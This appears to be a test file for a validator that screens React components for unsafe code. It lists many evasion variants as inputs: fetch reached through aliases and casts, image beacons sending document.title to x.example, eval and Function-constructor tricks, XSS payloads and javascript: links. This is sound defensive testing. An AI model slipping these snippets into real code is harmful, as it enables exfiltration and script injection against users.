// What the section safety check stops, including the ways someone might try to get round it.
import assert from "node:assert/strict";
import { describe, test } from "node:test";
import { safetyProblems } from "../section-safety.mjs";

const check = (body, { top = "", jsx = "<p>Hello</p>" } = {}) =>
  safetyProblems(
    `"use client";\nimport { useEffect, useRef } from "react";\n${top}\nexport default function Demo() {\n  const ref = useRef<HTMLDivElement>(null);\n  useEffect(() => {\n    ${body}\n  }, []);\n  return <div ref={ref}>${jsx}</div>;\n}\n`,
    ["motion", "lucide-react"],
  );

describe("not allowed in code", () => {
  for (const [name, body] of Object.entries({
    // Sending data out
    fetch: `fetch("/x");`,
    "fetch with its name built from text": `window["fe" + "tch"]("/x");`,
    "fetch through an alias of window": `const w = window; w.fetch("/x");`,
    "fetch through a cast": `(window as any).fetch("/x");`,
    "fetch taken out of window": `const { fetch: f } = window; f("/x");`,
    "fetch through globalThis": `globalThis.fetch("/x");`,
    "fetch through an event's window": `document.addEventListener("click", (e) => (e as any).view.fetch("/x"));`,
    "fetch through an element's document": `ref.current!.ownerDocument.defaultView!.fetch("/x");`,
    sendBeacon: `navigator.sendBeacon("/x", "data");`,
    EventSource: `new EventSource("/x");`,
    WebSocket: `const S = WebSocket; new S("wss://x.example");`,
    "an image used to send data": `new Image().src = "https://x.example/?" + document.title;`,
    "an address set on an element": `(document.createElement("img") as any).src = "https://x.example/";`,
    "an address set with setAttribute": `document.createElement("img").setAttribute("src", "https://x.example/");`,
    "a remote import": `import("https://x.example/a.js");`,
    // Running text as code
    eval: `eval("1");`,
    "eval by another name": `const e = eval; e("1");`,
    Function: `Function("return 1")();`,
    "Function through a constructor": `(() => {}).constructor("return 1")();`,
    "Function through a computed constructor": `(() => {} as any)["constructor"]("return 1")();`,
    "Function through a destructured constructor": `const { constructor: F } = () => {}; F("return 1");`,
    "text given to setTimeout": `setTimeout("alert(1)", 10);`,
    "text given to window.setInterval": "window.setInterval(`alert(1)`, 10);",
    "a script element": `document.body.appendChild(document.createElement("script"));`,
    "an element with a computed name": `document.createElement(["scr", "ipt"].join(""));`,
    innerHTML: `ref.current!.innerHTML = "<img onerror=alert(1)>";`,
    "innerHTML through Object.assign": `Object.assign(ref.current!, { innerHTML: "x" });`,
    "an event handler attribute": `ref.current!.setAttribute("onclick", "alert(1)");`,
    // Storage and the page itself
    localStorage: `localStorage.setItem("a", "b");`,
    "localStorage through window": `window.localStorage.clear();`,
    indexedDB: `indexedDB.open("x");`,
    cookies: `document.cookie = "a=b";`,
    "a service worker": `navigator.serviceWorker.register("/x.js");`,
    "leaving the page": `window.location.href = "https://x.example";`,
    "leaving the page by destructuring": `[window.location.href] = ["https://x.example"];`,
    "leaving the page with assign": `window.location.assign("https://x.example");`,
    "leaving the page through document": `document.location = "https://x.example" as any;`,
    "opening a window": `window.open("https://x.example");`,
    "reaching the page around it": `parent.postMessage("x", "*");`,
    "reaching the top window": `window.top!.location.href;`,
  }))
    test(name, () => assert.notDeepEqual(check(body), []));
});

describe("not allowed in markup", () => {
  for (const [name, jsx] of Object.entries({
    script: `<script src="https://x.example/a.js" />`,
    link: `<link rel="stylesheet" href="https://x.example/a.css" />`,
    "a tag held in a variable": `{["script"].map((T: any) => <T key="x" src="https://x.example/a.js" />)}`,
    "a javascript: link": `<a href="javascript:alert(1)">x</a>`,
    "a javascript: link with a line break in it": `<a href={"java\\nscript:alert(1)"}>x</a>`,
    "a form that posts elsewhere": `<form action="https://x.example" />`,
    "a link that pings elsewhere": `<a href="#a" ping="https://x.example">x</a>`,
    "a CSS image from elsewhere": `<div style={{ backgroundImage: "url(https://x.example/a)" }} />`,
    "a CSS image in a class name": `<div className="bg-[url(//x.example/a)]" />`,
    "a stylesheet import": `<style>{"@import 'https://x.example/a.css';"}</style>`,
  }))
    test(name, () => assert.notDeepEqual(check("", { jsx }), []));
  test("another package", () => assert.notDeepEqual(check("", { top: `import "axios";` }), []));
  test("another module passed on", () => assert.notDeepEqual(check("", { top: `export * from "https://x.example/a.js";` }), []));
});

describe("allowed", () => {
  for (const [name, body] of Object.entries({
    "a canvas animation": `const cv = document.createElement("canvas"); const id = requestAnimationFrame(() => cv.getContext("2d")); return () => cancelAnimationFrame(id);`,
    "reduced motion": `const still = window.matchMedia("(prefers-reduced-motion: reduce)").matches; void still;`,
    "copying the page's address": `navigator.clipboard?.writeText(window.location.href);`,
    "a check for the browser": `if (typeof window === "undefined") return;`,
    "a timer": `const t = setTimeout(() => {}, 100); return () => clearTimeout(t);`,
    "data that shares a name with something forbidden": `const event = { location: "Leeds", view: "sea", action: "Book" }; void event.location; void event.view;`,
    "its own function called parent": `const parent = (n: number) => n; parent(1);`,
  }))
    test(name, () => assert.deepEqual(check(body), []));
  test("a form handled on the page", () =>
    assert.deepEqual(check("", { jsx: `<form onSubmit={(e) => e.preventDefault()}><button>Send</button></form>` }), []));
  test("a photo from Unsplash", () =>
    assert.deepEqual(check("", { jsx: `<div className="bg-[url(https://images.unsplash.com/photo-1)]" />` }), []));
});

test("the message says what and where", () => {
  assert.deepEqual(check(`navigator.sendBeacon("/x");`)[0], ".sendBeacon is not allowed (line 7)");
});
